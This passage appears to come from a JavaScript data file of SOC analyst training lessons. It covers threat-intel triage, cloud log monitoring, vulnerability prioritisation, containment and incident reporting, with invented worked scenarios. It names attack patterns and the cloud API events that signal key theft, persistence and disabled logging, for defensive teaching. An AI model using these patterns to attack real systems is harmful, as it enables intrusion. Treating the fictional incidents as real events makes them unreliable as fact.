        { h: 'The intelligence pyramid: strategic to tactical', md: `**Strategic intel** — who attacks our industry, why, with what appetite (feeds executive risk decisions). **Operational intel** — campaigns, TTPs, actor profiles (feeds detection engineering and hunt priorities). **Tactical intel** — the atomic observables: hashes, IPs, domains, URLs (feeds block lists and alert enrichment). L2 mostly consumes tactical + operational. The failure mode to avoid: drowning in tactical IOCs that decay in days while ignoring TTPs that never expire.` },
        { h: 'The Pyramid of Pain', md: `Bianco's pyramid ranks indicators by how much they *hurt* the attacker when you block them:
| Indicator | Attacker pain | Why |
| --- | --- | --- |
| Hash | Trivial | Recompile = new hash |
| IP | Easy | Cheap to rotate |
| Domain | Simple | Small cost |
| Network/host artifacts | Annoying | Must retool |
| Tools | Challeng | Must rewrite |
| **TTPs** | **Hurts** | Must retrain and rethink |
Chasing IPs/hashes blocks yesterday's attack. Matching TTPs (behavior patterns) catches tomorrow's. Every escalation you write should climb the pyramid one level above raw IPs.` },
        { h: 'IOC lifecycle and confidence', md: `An IOC is born (observed in an incident or feed), **enriched** (context: malware family, campaign, first/last seen), **scored** (confidence: single-source low → multi-source corroborated high), **applied** (block lists, detections, hunts), then **decays** (attackers rotate infrastructure; stale IPs get reassigned to innocent customers). Retiring IOCs on schedule matters as much as adding them — a firehose without decay becomes a false-positive machine. Record source and timestamp with every indicator in your tickets.` },
        { h: 'Attribution: read it with professional skepticism', md: `Vendor reports say "APT-41 or a proxy thereof did X". Attribution chains (infrastructure overlap → tooling overlap → tradecraft) are probabilistic and political. As an operator: **copy the TTPs, cite the attribution**. Your job is response, not geopolitics — but the *campaign* context ("this actor exfiltrates for espionage, does not deploy ransomware") does change your containment posture, so consume campaign reporting seriously while holding names loosely.` },
        { h: 'Feeding and consuming intel in a SOC', md: `Inputs: commercial feeds, ISAC/sector sharing, open sources (abuse.ch, OTX), vendor reports, and **your own incidents** (the highest-fidelity source you will ever have). Outputs your SOC should produce: IOC packages for blocking, TTP mappings for detection engineering, and incident summaries for the sector. Standards: **STIX/TAXII** for machine exchange, MISP for collaborative management. The operational test of intel: did it change a decision (block, hunt, patch) within its lifetime?` },
      ],
      tips: [
        'Before blocking any feed-supplied IOC, check its age. IPs older than ~6 months without re-validation are often innocent reassignments — FP generators.',
        'Every incident you close should produce at least one pyramid-climbing indicator: a network artifact, a tool signature, or a TTP-based detection idea.',
      ],
      worked: {
        scenario: 'A feed drops an urgent IOC package: IP 198.51.100.88 tied to a ransomware crew, first seen 8 months ago, plus a JA3 hash and a domain. A junior analyst proposes blocking all three at the firewall immediately and closing the task.',
        steps: [
          { action: 'Check indicator age against your own telemetry', detail: 'Gateway queries show 198.51.100.88 last touched your perimeter 7 months ago for 40 seconds, and whois history shows the ASN block reassigned to a hosting provider 5 months ago. An 8-month-old IOC without re-validation is a classic false-positive generator — blocking it is low value and risks an innocent customer.' },
          { action: 'Score the higher-pyramid indicators and hunt them instead', detail: 'The JA3 fingerprint matches the loader observed in your own incident last quarter, and the domain resolves inside a subnet that also hosted your historic C2. Tooling and network artifacts sit far above a stale IP on the Pyramid of Pain, so these two receive the hunting priority.' },
          { action: 'Convert the TTPs into a hunt, not just a blocklist', detail: 'The report describes 60-second jittered beacons to fresh domains with Go-library TLS. You run the conn.log interval-regularity query fleet-wide and flag two hosts with low-CV callbacks to never-before-seen domains — the TTP found what the stale IP never would have.' },
          { action: 'Record source, confidence and decay date for what you keep', detail: 'The two surviving IOCs enter the ticket with feed source, retrieval timestamp, confidence (medium: single external source, corroborated once internally) and a 30-day decay review. The rejected IP is annotated with the reason so the next analyst does not re-litigate it.' },
        ],
        verdict: 'Two of the three indicators survive with medium confidence and drive a TTP-based hunt that flagged two hosts; the 8-month-old IP is rejected as likely reassigned infrastructure. Evidence: whois reassignment history, 7-month-old single-touch telemetry, and the internal JA3 match. Unknown: whether the two flagged hosts are C2 or a vendor sync product — endpoint attribution is the next collection step before any containment.',
      },
      mistakes: [
        'Blocking feed IOCs wholesale without age or telemetry checks. Stale IPs get reassigned to innocent parties, and a blocked hosting provider IP can take a production dependency down with it.',
        'Citing vendor attribution as fact in tickets. Attribution is probabilistic and contested; copying the TTPs while citing the report as one source keeps your work testable.',
        'Collecting IOCs without decay. A blocklist that only grows becomes a false-positive machine within a quarter and trains responders to ignore it.',
      ],
      practice: {
        guided: 'Place the feed package indicators (IP, JA3, domain) on the Pyramid of Pain yourself and write the one-sentence justification for each placement. Then annotate which of the three you would hunt versus block, and why.',
        challenge: 'Leadership asks for a weekly intel brief after a sector ISAC alert. Draft the three-line operational summary (campaign TTPs, what to hunt, what to block) and name where each line routes: detection engineering, hunt, or perimeter.',
      },
      takeaway: 'On shift you will consume feed IOCs weekly, and this discipline — age check, pyramid ranking, confidence scoring, decay dates — is the difference between blocking yesterday and hunting tomorrow. The stale-IP rejection and the TTP-driven hunt that flagged two hosts show the exact decision an L2 makes every week when intel packages land.',
    },
    // ----------------------------------------------------------
    {
      id: 'l2-08', title: 'Cloud security monitoring', mins: 10,
      objectives: [
        'Explain the shared responsibility inversion and why identity and misconfiguration dominate cloud incidents.',
        'Recognize the high-value CloudTrail and Entra ID events (key creation, root logins, public buckets, StopLogging).',
        'Investigate cloud incidents by principal baseline, full activity timeline and affected-resource quantification.',
        'Contain cloud access correctly by deactivating keys before deletion and revoking sessions and grants.',
        'Root-cause credential leaks and translate findings into guardrails (least privilege, MFA, SCPs, CSPM).',
      ],
      sections: [
        { h: 'The shared responsibility inversion', md: `In cloud, the SOC monitors an **API surface** instead of (mostly) a network. Your telemetry is control-plane logs: **AWS CloudTrail** (every API call: who, from where, what action on which resource), **Azure Activity Log + Entra ID sign-in logs**, GCP Cloud Audit Logs. The novel cloud attack classes are mostly *identity and misconfiguration* abuse — because in cloud, a stolen credential is the new exploit.` },
        { h: 'The high-value events', md: `- \`CreateAccessKey\` / \`CreateUser\` / \`AttachUserPolicy\` / \`PutRolePolicy\` — persistence via new credentials
- \`ConsoleLogin\` from unusual ASN/country — especially **root** (\`<root_account>\` should be quiet, MFA-enforced)
- S3 \`GetObject\` bulk patterns / \`PutBucketPolicy\` public (\`Principal: "*"\`) — exposure and exfil
- \`UpdateLoginProfile\` — attacker locking out the real user
- Entra: \`Add app ...\` service principal with broad API permissions; consent grants
- Disabled CloudTrail (\`StopLogging\`/DeleteTrail) — a page-worthy event by itself` },
        { h: 'Cloud attack patterns worth memorizing', md: `**Credential compromise → key abuse from outside**: access keys leak (GitHub commits, infostealers), then scripted API calls from hosting providers (no MFA on API keys!). **Consent phishing**: malicious OAuth app granted tenant-wide data access. **Public storage exposure**: buckets/storage misconfigured public, found by scanners within *hours*. **Cryptojacking**: stolen credentials launch GPU instances. **Cross-account pivot**: compromised vendor account assumed-role into yours. Each has a distinct log signature in the list above.` },
        { h: 'Guardrails the SOC relies on', md: `Cloud defense-in-depth that your alerts sit on top of: **IAM least privilege** (no wildcard policies), **MFA everywhere** (especially break-glass), guardrails like SCPs/conditional access, **CIS benchmark** configuration baselines, and CSPM tooling flagging public exposure. When you investigate a cloud alert, the fastest context is "what *should* this identity do?" — the policy document — versus what the logs show it *doing*.` },
        { h: 'Investigation workflow for cloud incidents', md: `(1) Identify the identity (IAM user? role? service principal?) and its legitimate baseline; (2) pull the full activity timeline for that identity (CloudTrail/Entra filtered by principal); (3) identify affected resources (what was read/created/modified — quantify data accessed); (4) contain: revoke keys (note: access keys can be *deactivated*, preserving evidence, before deletion), revoke sessions, quarantine resources; (5) root-cause the credential leak (repo scan, phishing, insider); (6) harden: policies, guardrails, detections from the TTPs observed.` },
      ],
      tips: [
        'CloudTrail `StopLogging` or trail deletion is page-worthy on its own — attackers disable the camera before acting.',
        'Deactivate stolen access keys first (preserves evidence), delete later. And assume any key committed to a repo is burned — rotate immediately.',
      ],
      worked: {
        scenario: 'GuardDuty raises a finding: the pipeline IAM user deploy-ci ran CreateAccessKey from 198.51.100.172 in a hosting ASN, 20 minutes after a legitimate deployment from your CI range. The key creation succeeded and CloudTrail shows follow-on DescribeInstances calls.',
        steps: [
          { action: 'Establish the identity baseline from the policy document', detail: 'deploy-ci is a pipeline identity whose policy allows s3:PutObject to two buckets and nothing else. DescribeInstances, CreateAccessKey or role assumption is already out of baseline — the fastest context in a cloud investigation is what the identity should do, read from the policy, versus what the log shows it doing.' },
          { action: 'Pull the full principal timeline and find the pivot', detail: 'CloudTrail filtered by principal shows: legitimate deploy from the CI range at 09:02Z, ListBuckets from 198.51.100.172 at 09:19Z, CreateAccessKey at 09:21Z, an AttachUserPolicy AdministratorAccess attempt at 09:22Z (denied), then 40 DescribeInstances calls. The pivot moment is the ASN change, and the denied escalation proves intent without proving success.' },
          { action: 'Quantify the affected resources from the activity timeline', detail: 'The 40 DescribeInstances calls enumerated the estate (read-only visibility); no GetObject appears against the two writable buckets and no data-plane reads are logged. Impact so far: infrastructure visibility, no evidenced data access — a scoping statement you can defend line by line.' },
          { action: 'Contain in the order that preserves the evidence', detail: 'Deactivate the created access key (deactivation preserves the artifact; deletion destroys it), revoke deploy-ci sessions, block the hosting ASN at the perimeter, and page the platform team to rotate the source credential — a repo scan then finds the key committed to a public repository 11 days earlier.' },
          { action: 'Feed the guardrail backlog with concrete alerting gaps', detail: 'The post-incident items write themselves: secret scanning on repositories, alerting on AttachUserPolicy failures, and an alert on CreateAccessKey by pipeline identities, which should never create keys. Each maps to the guardrail categories from the lesson.' },
        ],
        verdict: 'Confirmed cloud credential compromise: the deploy-ci key leaked via a public repository 11 days before use, then replayed from hosting infrastructure to enumerate the estate and create a persistence key. Evidence: the ASN pivot in CloudTrail, the out-of-baseline API sequence, and the repository match. Not achieved by the attacker: AdministratorAccess (denied) and any evidenced data-plane read. Unknown: whether enumeration output was the goal or staging for a later phase.',
      },
      mistakes: [
        'Deleting a malicious access key as the first action. Deactivation preserves the artifact and stops the access; deletion burns evidence you will want for the timeline.',
        'Investigating cloud alerts event-by-event without the identity baseline. A CreateAccessKey that terrifies for one identity is routine for another; the policy document is the context.',
        'Treating CloudTrail control-plane silence as safety. Data-plane events (S3 GetObject patterns) are logged separately, and an investigation that reads only management events misses exfiltration.',
      ],
      practice: {
        guided: 'From the deploy-ci CloudTrail extract, mark every event as in-baseline or out-of-baseline against the stated policy. Then identify the exact timestamp of the ASN pivot and the denied escalation event, and write one sentence on why the denial matters.',
        challenge: 'The root account shows a successful ConsoleLogin from a new country with MFA satisfied. Write your first four queries in order, name the two account-level actions you take while investigating, and state which CloudTrail event would reveal persistence.',
      },
      takeaway: 'Cloud investigation is principal-baseline thinking: read the policy, pull the full timeline, quantify the resources touched, then contain in the order that preserves evidence. The deploy-ci case is the most common cloud incident shape — leaked long-lived key replayed from hosting infrastructure — and the deactivate-before-delete habit plus the never-should-CreateAccessKey alert are the two practices you will reuse constantly.',
      killChain: ['Actions on Objectives'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-09', title: 'Vulnerability management for responders', mins: 8,
      objectives: [
        'Prioritize vulnerabilities using the KEV, EPSS and CVSS-on-exposed-assets ordering and defend it.',
        'Adjust triage by exposure, data sensitivity and available mitigations rather than raw severity.',
        'Shift into incident response when a vulnerability is detected being exploited, and hunt for persistence afterward.',
        'Validate scanner noise and report detection coverage for top CVEs to the program.',
        'Run the zero-day loop: exposure inventory, mitigation, retro-hunt, patch tracking.',
      ],
      sections: [
        { h: 'The triage stack: CVSS, EPSS, KEV', md: `**CVSS** scores technical severity (0–10) but is context-blind — a 9.8 on an unreachable internal service is paperwork. **EPSS** gives the *probability* of exploitation in the wild in the next 30 days — a better ranker. **KEV** (CISA Known Exploited Vulnerabilities catalog) is ground truth: being actively exploited *now*. Working priority order: **KEV > high-EPSS > high-CVSS on exposed assets > everything else**. A 7.2 KEV outranks a 9.8 non-KEV every single time.` },
        { h: 'Exposure changes everything', md: `The same CVE on an internet-facing exchange server and on a lab VM are different incidents. Triage questions: is the asset **internet-exposed** (check egress/ingress maps, external scan data)? does it hold or access **sensitive data**? is there a **workaround/mitigation** (virtual patching at WAF, feature disable) while the patch schedules? Asset criticality + exposure + exploitability = response priority, and it feeds who gets paged.` },
        { h: 'Vulnerability-driven incidents', md: `When exploitation of a specific CVE is *detected* (not just patched), the workflow shifts to incident response: contain the exploited host, hunt for the exploitation signature across the estate (specific URIs/user-agents for web exploits; process chains for local privilege escalation), assume persistence until proven otherwise, and treat applied patches as *eradication*, not the finish line. Patching evicts the *vulnerability*; only investigation evicts the *intruder*.` },
        { h: 'Working with IT and scanners', md: `The SOC's role in the vulnerability program: validate scanner noise (auth vs unauth scans cause FPs), correlate "vulnerable asset" lists with exposure data, escalate KEV-infra cases with response deadlines, and — the high-value L2 contribution — report **detection coverage** for top CVEs: "if someone exploits this, do we alert?" A vulnerability nobody can detect being exploited is a leap of faith.` },
        { h: 'Zero-days and emergency response', md: `When a zero-day lands in the news cycle (vendor advisory, CISA emergency directive): (1) inventory exposure — *do we run the affected versions?* — within hours, not weeks; (2) apply mitigations (WAF rules, feature disable, network blocks on exploit signatures); (3) hunt retroactively — the zero-day may have been used *before* disclosure (check for the exploit IOCs over the past months of logs); (4) track patch progress to closure. This loop is the SOC at its most visible to executives.` },
      ],
      tips: [
        'KEV beats CVSS. A 7.5 in the Known Exploited Vulnerabilities catalog is a bigger emergency than a 9.8 that has never been seen in the wild.',
        'Patching removes the vulnerability, not the intruder. Any confirmed exploit requires an investigation for persistence and follow-on activity.',
      ],
      worked: {
        scenario: 'A KEV entry drops for a file-transfer appliance CVE (CVSS 9.8) with public exploit code. Your estate runs 6 internet-exposed and 14 internal instances of the affected version, scanner noise is flooding the queue, and the vendor patch is 9 days out.',
        steps: [
          { action: 'Split the estate by exposure before anything else', detail: 'The 6 internet-facing appliances jump the emergency class: public exploit plus KEV plus exposure. The 14 internal instances stay on the normal patch track unless hunting finds exploitation, because the same CVE on an unreachable service is a different incident.' },
          { action: 'Apply mitigations while the vendor patch is pending', detail: 'WAF virtual patching blocks the known exploit URI pattern at the edge, the admin interface is restricted to the management VPN, and the vendor workaround (disabling the affected API route) is applied. Mitigation buys the 9 days without pretending to be eradication.' },
          { action: 'Retro-hunt 90 days of logs for pre-disclosure exploitation', detail: 'Access logs queried for the exploit signature return two hits on one appliance 5 weeks ago, each followed by a POST to the backup API and a 1.1 GB outbound transfer to a hosting IP. The zero-day was used before disclosure — this is now an incident, not a patch task.' },
          { action: 'Hunt for attacker persistence on the exploited host', detail: 'EDR shows a new service installed on that host the day after the first exploit hit (Event 7045, binary in a user-writable path) and one Run value under a service account hive. Patching would have evicted the vulnerability while leaving both persistence points — this is why confirmed exploitation converts to IR.' },
          { action: 'Report detection coverage and close the vulnerability loop', detail: 'You confirm the WAF rule would alert (not just block) on future attempts, hand the persistence artifacts to detection engineering as rule ideas, and track all 20 instances to patched status with dates. The KEV deadline is documented as met across the estate.' },
        ],
        verdict: 'One of 6 exposed appliances was exploited roughly 5 weeks pre-disclosure, evidenced by matching exploit signatures in access logs, the follow-on backup API call, and 1.1 GB of egress. Persistence (a planted service and a Run value) was found, so the host goes to rebuild rather than patch. Unknown: the content of the 1.1 GB transfer — PCAP was not retained and the file naming suggests configuration data, so the data-owner conversation remains open.',
      },
      mistakes: [
        'Ranking by CVSS alone. A 9.8 that has never been exploited loses to a 7.2 in KEV; the priority order exists because severity scores do not carry attacker intent.',
        'Treating the patch as the finish line. Patching removes the vulnerability, not the intruder; any confirmed exploitation requires a persistence hunt on the exploited host.',
        'Accepting scanner output unvalidated. Unauthenticated scans report half the picture and produce false closures — know which scan type produced the finding before you act on it.',
      ],
      practice: {
        guided: 'Take the 20-instance estate and produce the prioritized work queue yourself: exposure class, mitigation applied, hunt status and patch date per group. Then justify the one instance you would page someone about tonight.',
        challenge: 'A new CVE has EPSS of 0.4 percent, CVSS 10.0, is not in KEV, and affects 40 internal build servers. Write the two-sentence triage decision and name the single question to the asset owner that could change it.',
      },
      takeaway: 'Vulnerability triage on the response side is the KEV-first stack plus exposure math, and the moment any CVE is seen exploited, your role flips from prioritization to incident response — hunt the signature retroactively and assume persistence until proven otherwise. The 9-day patch gap in the worked case is realistic, and the mitigations-versus-eradication distinction is exactly the sentence you will need when leadership asks whether the patch means the incident is over.',
      killChain: ['Exploitation'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-10', title: 'Containment, eradication and recovery', mins: 9,
      objectives: [
        'Choose containment actions that balance blast radius against evidence loss, and document each decision with rationale and timestamp.',
        'Run the systematic containment sequence for endpoint, identity and email-borne compromise.',
        'Gate eradication exit on the root-cause question: could the attacker return with what they still hold?',
        'Decide rebuild versus clean using the industry default and its documented exceptions.',
        'Run recovery under a recurrence watch and write the report that survives audits and insurers.',
      ],
      sections: [
        { h: 'Containment decisions: speed vs evidence', md: `Containment choices trade blast-radius against evidence loss. **Network isolation** (EDR containment, switch port, security group) stops spread while preserving disk/memory — the default. **Power-off** destroys memory evidence (encryption keys, injected code) — reserve for ransomware actively encrypting or destructive attacks. **Account disable** halts identity abuse but tips the attacker that they are seen. Document the decision + rationale + timestamp for each action: in the post-incident review, the containment timeline is the spine of the story.` },
        { h: 'Systematic containment for confirmed compromise', md: `A confirmed endpoint compromise triggers: isolate host → capture volatile data (if forensics-capable) → block C2 IOCs (domain, IP, JA3) at proxy/DNS/firewall → hunt those IOCs fleet-wide → identify and reset compromised credentials → purge persistence (tasks, services, Run keys, WMI subs). For identity compromise: revoke tokens/sessions → reset → re-enroll MFA → audit OAuth grants and mailbox rules. For email campaigns: purge + block + recipient sweep (opened/clicked/submitted).` },
        { h: 'Eradication: removing the root cause', md: `Eradication means the attacker's *mechanism of return* is gone: every persistence point removed, every exploited vulnerability patched or mitigated, every dropped tool located (by hash **and behavior**), and stolen credentials rotated. The question that gates exit from eradication: *"if the attacker still had their stolen key, could they get back in?"* If yes, you are not done. Cross-reference: persistence found on patient zero → sweep the same technique across all plausible targets.` },
        { h: 'Rebuild vs clean', md: `Industry answer for endpoints: **rebuild (reimage) compromised hosts** — the cost of missing one implant on a "cleaned" box exceeds the cost of an hour of reimaging. Cleaning is acceptable only for clearly-bounded cases (a browser commodity infection fully removed by EDR quarantine, with corroborating clean telemetry). Servers have different math (business criticality, rebuild complexity) — that decision belongs to IR leadership with your evidence in hand. When in doubt, rebuild; when rebuilding is impossible, forensic-grade verification.` },
        { h: 'Recovery and the recurrence watch', md: `Recovery restores service *under monitoring*: systems rejoin production, data restored from clean backups, and heightened detections watch the attacker's known TTPs for weeks. Set explicit **recurrence indicators** (C2 domains, accounts, tools) with alert thresholds; agree the watch period (30–90 days) up front. The incident formally closes when the watch expires clean — not when the services come back.` },
        { h: 'Writing the incident report', md: `The final deliverable: executive summary (what happened, business impact, in plain language), timeline (all times UTC, sourced), scope (assets/users/data), root cause and entry vector, what worked/failed in detection and response, and a numbered remediation plan with owners and deadlines. Write it so a non-technical executive can read page one, and a peer analyst can reconstruct your investigation from the rest. This document outlives the incident — audits, insurers, and courts may read it.` },
      ],
      tips: [
        'Default containment is network isolation — it stops the attack but preserves memory evidence. Power-off is for ransomware actively encrypting, almost nothing else.',
        'The eradication exit question: "if the attacker still had their stolen key, could they get back in?" Yes = not done.',
      ],
      worked: {
        scenario: 'A wiper-adjacent loader (per malware triage) is confirmed on 2 of 60 file servers and encryption has started on one. The executive team is asking for a go/no-go on taking the file-share cluster offline, and you are the analyst on the bridge.',
        steps: [
          { action: 'Contain by mechanism, starting with the fastest options', detail: 'EDR network containment hits the two confirmed hosts immediately; the actively encrypting host is powered off per playbook (active encryption is the power-off exception) while the second keeps memory capture for forensics. Every action is logged with timestamp and rationale for the post-incident timeline.' },
          { action: 'Block the C2 and sweep the IOCs fleet-wide', detail: 'The C2 domain from triage (updates-svc[.]example) and its JA3 go to proxy and DNS sinkhole, and the fleet-wide EDR hunt for the mutex and loader hash returns zero additional hosts. Containment scope is now evidence-based, which is what the go/no-go call needed.' },
          { action: 'Check backup integrity before recovery promises are made', detail: 'The backup team confirms the previous night snapshots are immutable and offline, with restore tests from 3 days ago succeeding. That single verified fact changes the executive conversation from crisis to scheduling — and it was confirmed before anyone promised a recovery timeline.' },
          { action: 'Sequence eradication work against the root-cause exit question', detail: 'The persistence sweep across both hosts (Run keys, services, tasks, WMI subscriptions) finds one planted service on the recovered host; the exploited file-transfer CVE is mitigated fleet-wide; the exposed service credentials are rotated. Exit question answered: with known stolen material rotated and the entry vector closed, return requires a new access path.' },
          { action: 'Bring the estate back under an explicit recurrence watch', detail: 'The cluster returns in staged batches under heightened detections for the loader TTPs, a 60-day recurrence watch on the C2 domain, mutex and credentials, and the report ships with the containment timeline as its spine. The incident closes when the watch expires clean, not when the shares came back.' },
        ],
        verdict: 'Spread was stopped at 2 of 60 hosts through immediate network containment and evidence-based IOC sweeps, with one power-off justified by active encryption and one memory capture preserved by isolation. Recovery credibility rests on verified immutable backups and a closed entry vector. Unknown: initial access involved valid credentials alongside the file-transfer CVE, so the credential-source question remains open at eradication exit and carries the recurrence watch.',
      },
      mistakes: [
        'Powering off everything for safety. Power-off destroys memory evidence and encryption-key recovery chances; network isolation is the default, and power-off has a narrow justified list.',
        'Declaring eradication complete when the alerts went quiet. Silence is not evidence; the exit gate is the root-cause question, not calm telemetry.',
        'Promising recovery timelines before backup integrity is verified. The backup status fact drives the executive conversation, and unverified optimism becomes a credibility debt the SOC pays later.',
      ],
      practice: {
        guided: 'Replay the bridge decision: given the 2-of-60 state, write the containment order you would issue (which hosts isolated, which powered off, what gets captured) with a one-line rationale and timestamp for each action. Then mark which single step preserves the most evidentiary value.',
        challenge: 'Ten days into a 60-day recurrence watch, the C2 domain resolves again from one host — a guest VM. Draft the bridge update in the four-part format and state whether the watch clock resets, with your reasoning.',
      },
      takeaway: 'This is the lesson you execute when pages fire: isolate by default, power off only for active encryption, log every action with rationale, verify backups before promising recovery, and gate eradication exit on the return question rather than quiet logs. The bridge scenario — 2 of 60 hosts, executives asking go/no-go — is the shape of a real major incident, and the containment timeline you build here becomes the spine of the l2-11 report.',
      killChain: ['Installation', 'Command and Control'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-11', title: 'Incident documentation and stakeholder communication', mins: 8,
      objectives: [
        'Build the incident timeline as you investigate, with UTC timestamps, evidence sources and confidence levels.',
        'Translate one incident into the five audience registers from SOC peers to executives.',
        'Run a disciplined update cadence during live incidents that keeps rumor out of the vacuum.',
        'Apply evidence-handling basics (copies, hashes, custody log) from the first hour of any case.',
        'Drive blameless post-incident reviews that produce owned and dated action items.',
      ],
      sections: [
        { h: 'The timeline is the investigation', md: `Every incident report is anchored by a **timeline**: timestamp (UTC), event, evidence source, confidence. Build it *as you go*, not at the end — memory is a lossy log store. Each entry cites its source (alert ID, log query, EDR event), and disputed facts are marked with confidence levels (confirmed / assessed / suspected). The timeline forces discipline: gaps in it are gaps in coverage or understanding, and they surface as "what happened between 02:14 and 03:40?" — the questions that matter.` },
        { h: 'Audiences and their languages', md: `| Audience | They need | Your register |
| --- | --- | --- |
| SOC peers | IOCs, queries, artifacts | Technical, complete |
| IR lead | Phase, scope, next actions | Operational |
| Executives | Business impact, risk, decisions | Plain, no acronyms |
| Legal/insurance | Facts, times, evidence custody | Precise, neutral |
| Users | What to do, by when | Short, kind, zero blame |
One incident, five translations. The executive version answers three questions: are we ok, will we be ok, and what does it cost?` },
        { h: 'Status updates during a live incident', md: `Cadence beats completeness: a brief update on a fixed rhythm (e.g. every 30–60 min for a major incident) even when it says "still scoping, no change". Format: what we know / what we are doing / what we need / next update time. Never let silence create a vacuum — vacuums get filled by rumor, and rumor reaches executives first. All incident comms belong in the designated channel (war room chat), never scattered across DMs.` },
        { h: 'Evidence handling basics', md: `Even mid-incident, evidence discipline starts: capture **copies** (logs exported, memory images, disk images) with timestamps and hashes; record who handled what and when (chain of custody); store in the incident evidence repository; never work on originals. Cases sometimes become legal matters months later — a report that cannot cite preserved evidence collapses exactly when it matters most. The habit costs minutes; the omission can cost the case.` },
        { h: 'The post-incident review that actually changes things', md: `Run it **blameless** within days while memory is fresh: timeline walkthrough, detection performance (what fired, what was missed, how long each phase took), response quality, and — the part that changes the future — **action items with owners and dates**: new detections, log-source fixes, patch/process changes. Review the action items at 30/90 days. A post-incident review without tracked follow-through is theater.` },
      ],
      tips: [
        'Build the incident timeline as you investigate, not at the end. Each line: UTC timestamp + event + evidence source + confidence.',
        'During a major incident, a "no change, still scoping, next update in 60 min" message is worth sending. Silence breeds rumor, and rumor outruns truth.',
      ],
      worked: {
        scenario: 'Your 4-hour containment of the WS-FIN-07 C2 case is done; the IR lead asks for the incident record while details are fresh. You have chat logs, EDR event IDs, proxy queries and a page of scratch notes with times in local time.',
        steps: [
          { action: 'Normalize every timestamp onto one UTC spine first', detail: 'Scratch notes say 03:41 local, the proxy log says 02:41Z, and the EDR event stores epoch time; all convert onto one UTC spine. The discrepancy in the scratch note (daylight saving offset) is caught before it becomes a wrong report fact — single-clock discipline starts in your own notes.' },
          { action: 'Draft the timeline with a source and confidence per line', detail: 'Each row pairs the event with its receipt: 02:38Z first beacon (conn.log, confirmed), 02:41Z analyst escalation (ticket, confirmed), 02:55Z EDR containment (EDR event ID, confirmed), 03:20Z C2 blocked (change reference, confirmed), 03:58Z process attribution (assessed, EDR join). Gaps between rows are listed as open questions rather than papered over.' },
          { action: 'Write the executive page in plain business language', detail: 'Three sentences: one compromised finance workstation identified through network monitoring, contained within 40 minutes with no evidence of data theft, hardware rebuilt and credential resets complete. No acronym survives into this paragraph, and it answers are-we-ok, will-we-be-ok, and what-did-it-cost.' },
          { action: 'Assemble the technical appendix so peers can reconstruct', detail: 'The queries (interval math and the EDR pivot), the IOC list with decay dates, and the technique mapping go in an appendix so another analyst can reconstruct the investigation. The document is written for two readers at once: the executive on page one, the peer in the appendix.' },
          { action: 'File evidence with hashes and a custody note', detail: 'The pcap slice, EDR export and proxy extracts are hashed with SHA-256, stored in the case repository with collector names and times, and referenced by hash in the report. Six weeks later an insurer asks for substantiation, and the custody note makes the answer take minutes instead of days.' },
        ],
        verdict: 'The incident record is complete: a single-clock UTC timeline with per-line sources and confidence, an executive page readable by non-specialists, a reconstructable technical appendix, and hashed evidence with custody notes. Every claim cites its artifact inline. The open question — the pre-containment tasking history of the implant — is stated as unknown in the report rather than assumed.',
      },
      mistakes: [
        'Writing the report from memory a week later. Memory is a lossy log store; the timeline built during the investigation is the only one that survives review.',
        'Mixing local time and UTC across artifacts. One clock discipline is a report-integrity rule, and a single unconverted timestamp can invalidate an otherwise correct chronology.',
        'Sending incident detail through DMs or side channels. Scattered comms create two versions of the truth, and the war-room channel log is itself evidence the report cites.',
      ],
      practice: {
        guided: 'Convert the three timestamps in the worked scenario (scratch note, proxy log, epoch) onto the UTC spine and write the four-line containment portion of the timeline with a source and confidence for each line. Then swap your draft with a peer and check for any line without a receipt.',
        challenge: 'Twenty-five minutes into a live incident, the IR lead asks for the first update. Write it in the four-part format with no acronyms, then write the one-line executive translation of the same status.',
      },
      takeaway: 'Documentation is not aftercare — the timeline you build as you investigate becomes the investigation, and the five-register translation skill is what makes your technical work land with executives, legal and peers alike. The WS-FIN-07 write-up in this lesson is the template you will reproduce on every case: UTC spine, sourced lines, plain-language page one, reconstructable appendix, hashed evidence.',
    },
    // ----------------------------------------------------------
    {
      id: 'l2-14', title: 'Analysis frameworks in practice: the Diamond Model and the Pyramid of Pain', mins: 12,
      objectives: [
        'Map any intrusion event onto the four Diamond Model vertices and identify which vertex your telemetry fills worst.',
        'Use Diamond pivots (infrastructure→victim, victim→capability, capability→adversary) as the correlation method for scoping an incident.',
        'Rank every indicator you touch on the Pyramid of Pain and state what blocking it actually costs the adversary.',
        'Escalate indicators upward: turn a hash hit into an artifact hunt and a domain block into a retrohunt.',
        'Rate threat intelligence with the Admiralty Code and share findings at the correct TLP 2.0 marking.',
      ],
      sections: [
        { h: 'Where these two models fit', md: `You already know two frameworks: the **kill chain** structures an intrusion's story, and **ATT&CK** names the behaviors precisely. Two more models complete the working set. The **Diamond Model** (Caltagirone, Pendergast & Betz, 2013) is the *correlation* lens — it operates at the level of a single event and turns scoping from instinct into a checklist. The **Pyramid of Pain** (David Bianco, 2013) is the *indicator strategy* lens — it ranks every IOC you will ever extract by how much it costs the adversary when you block it. Neither replaces the other two; a senior investigation uses all four: kill chain for the narrative, ATT&CK for the names, Diamond for the pivots, Pyramid for what you do with what you found.` },
        { h: 'The Diamond Model: four vertices, one event', md: `Every intrusion event connects four vertices: an **Adversary** deploys a **Capability** over **Infrastructure** against a **Victim**. The model's discipline is completeness: name all four for every event, and be honest about which vertices your telemetry actually fills. Capability and Victim are usually rich (EDR sees the process, you know the host). Infrastructure is often thin (one IP from one log). Adversary is *never* observed — it is inference from patterns, and the model forces you to label it as such. The uncomfortable but useful rule: if your incident note has one diamond, you have not finished walking the pivots. An intrusion is a **chain of diamonds** linked by shared features.` },
        { h: 'Pivoting: the model becomes a method', md: `The model's real power is that any feature on any vertex leads to every other vertex — a pivot. The recurring pairs: **Infrastructure→Victim** — *which other internal hosts touched this IP, domain or certificate in the window ±7 days?* (your scoping question for every C2 case). **Victim→Capability** — *what else ran on this host in the same window that we have not explained?* (your explanation-of-host question). **Capability→Adversary** — *which actor families use this loader, packer or C2 framework?* (your sanity-check on attribution). Apply the CRIMSON TOLL pattern: a breach-dump credential (adversary inferred) → VPN session from a residential proxy (infrastructure pivot) → loader with scheduled-task persistence (capability pivot) → HTTPS beacon matching a known JARM (infrastructure→adversary again) → staged archive with no egress observed (the diamond stays open).` },
